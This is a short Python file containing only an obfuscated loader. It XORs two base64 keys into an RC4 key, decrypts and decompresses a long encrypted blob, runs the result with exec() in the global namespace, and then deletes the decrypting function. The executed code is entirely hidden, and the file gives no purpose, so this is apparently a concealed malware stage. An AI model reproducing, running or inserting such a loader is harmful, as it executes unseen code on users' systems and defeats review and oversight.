def _MjuhwxXWGDyFsqR(D,a,b):
 import zlib,binascii
 A=binascii.a2b_base64
 k=bytes(x^y for x,y in zip(A(a),A(b)))
 S=list(range(256))
 j=0
 for i in range(256):
  j=(j+S[i]+k[i%len(k)])&255
  S[i],S[j]=S[j],S[i]
 i=0
 j=0
 o=bytearray()
 for c in A(D):
  i=(i+1)&255
  j=(j+S[i])&255
  S[i],S[j]=S[j],S[i]
  o.append(c^S[(S[i]+S[j])&255])
 return zlib.decompress(bytes(o),-15).decode('utf-8')
exec(_MjuhwxXWGDyFsqR(b'EJzKgiYTQ6xrdN6i9jNTnfl/h3eUCPcMiEQIOlpVblHGOgEvGuFdw0R5/VP8HIYa5bDjU8DlWvDfh3i7lUnJyQRWdlLMLnYWHOdSJJJqG744MiA5X3RAE4Cqifl/3aaeqwvC1PWGikHIoTAFjbSJh0zQjbnIE3G5SNHdHezufkWpqUbHspjMgY3hdaNXrtF+7prYi2MSjk14TX9R6JuYomf1RzhxUV6rIN2JCfhqU2K2l/wLSt/Mh2EBjpIcOHLhI6v8RNCJ4aA3d6NjeI9TIqfxVuUOfeno7yMg4B8eBMO/Iyfwdk3oij8cGQXUmO1wjtAHcnLqNOkLOJN50GwgBCB4qrgVLYTpvw0dOCxh7oRuqH+hm+BLbQoA4ve7k+dfQ2YXSQ+hrVcAVvGTsIBjuiO0Y8ssBWpB+FYeBTpXiYoJLTYFTY6GT5ZOYlyLy4oaSNxn/EMYRPoZ/WT0KC21EVYpxTEBMqwzI91Yk0R3h8GBhO+fd33HBK46O9oJjM498P/yLexUlAasf4Ca0CgmgY86eLBeahGoWD61gf7D4uhdyvUO2LimHE6IZgfIIbfkgq0Rf1/F2MvPTUWNF8yxCr2juK2yc147ADtmqkcy27n6QTtmVeUjRrOShlzdfckzYAJVVs0RuAnz4UxAvjenNjLSnI2d+hwgeJsEcKlA8DTBYWn1njGCusuOqeUle0aYatMte0dHCzHh/1X0a4CuTy0oaU6N4BFbXpQBvsDmGqK8UZ1LzFv7ughHjPtKnbBPWUpi5w6tmkbJsXbgkUqznMX1Q3PATaRFh7jCgpsHh4t4yZSnV4qiku0LG1vsBrZHbbpuUgp7BLO5MzzOB90oaKY9SOQ0k2QrQau8o2lgCd0g+lv5J6ddq3d2wi4ptR8qNa+nfbAOOM0DIYRHZX2QUrpq0mxquz+YYMmQrkatqvEZ7FdBgdS9mBj2nmbAQpoCoygZVRIvhouqHQy3YV1EKpKEQTdLMVwVHw+XKkEXUPfMcVkG8gKkzNdokeowbhawWwT+DLi32lSW19gKWvFSXsT29Qu1pfmh1xF6mPBLukMNm4+qkOd1YgcX612PYBMOYXNjkUusKsXj97+7aFlEdkHHgS8MmUHqclA+hUM5vYb2M6eZeEcOh/m9DvtIw2JlFLJvQD76PumZhHeqnwgy9IRsjm1mWmXYx6PlzZa0lMSexfjpy1yqDj4lF99DUyFKX7qDoUjLKd9L2fhr8N+MuGRhJJyY+fFdb7WvV37q3oPV7LiSy+d0XO1Z0DVTgrbx1ztN1QlE1ZAzmD4QJ3+ubR4tvCss3QOPRYMrgDdyevelv0kmwb3tgB/GTUTiutOE1y8RyXQEWw9RX9DpKRbs4dE0H0YfD7/objxzISZPpHvrnFT6s7dBnyC9GlYw8woInqkeEoWHbM4wAcUKgfsbfH2jsxsgAFgEcMFeWz6uvRN2u/x23mdr+89QEfilcAbvMcT9hM/wpO4N2gxCC1N/X5fGML6IOXl9eE8wRJJZj0lIKZtFp/Cu2voRF1VycZj76MXrVNr9xLIS067ViTBxoZjvNnw2l9lquZ7ecZsvWv8sISB1lL5Qi/6438cvb4ux43CvKJyJQf9pxWufWMICR7A9Jbhi1QXPfwJ/UVnowLmvxFnK7adoKfJsTUln9hXpVtvEpuuzQzf5osBCVWeJ7lzvnA2L1xfD9sJK0EpwvLK0wpXwd3mAWXNiEb9ocDkvcs6qEl+0PQ0FN7WH/9GpoJhoTZtEaB4s5Gv2f7bYVVbb9rJFw4DHjoKFOR2rrbuFMT37tMc=',b'/UWWUXxA+ruBaspWSeQzKw==',b'tULyy75HTfBhzAH0hXLFQQ=='),globals())
del _MjuhwxXWGDyFsqR
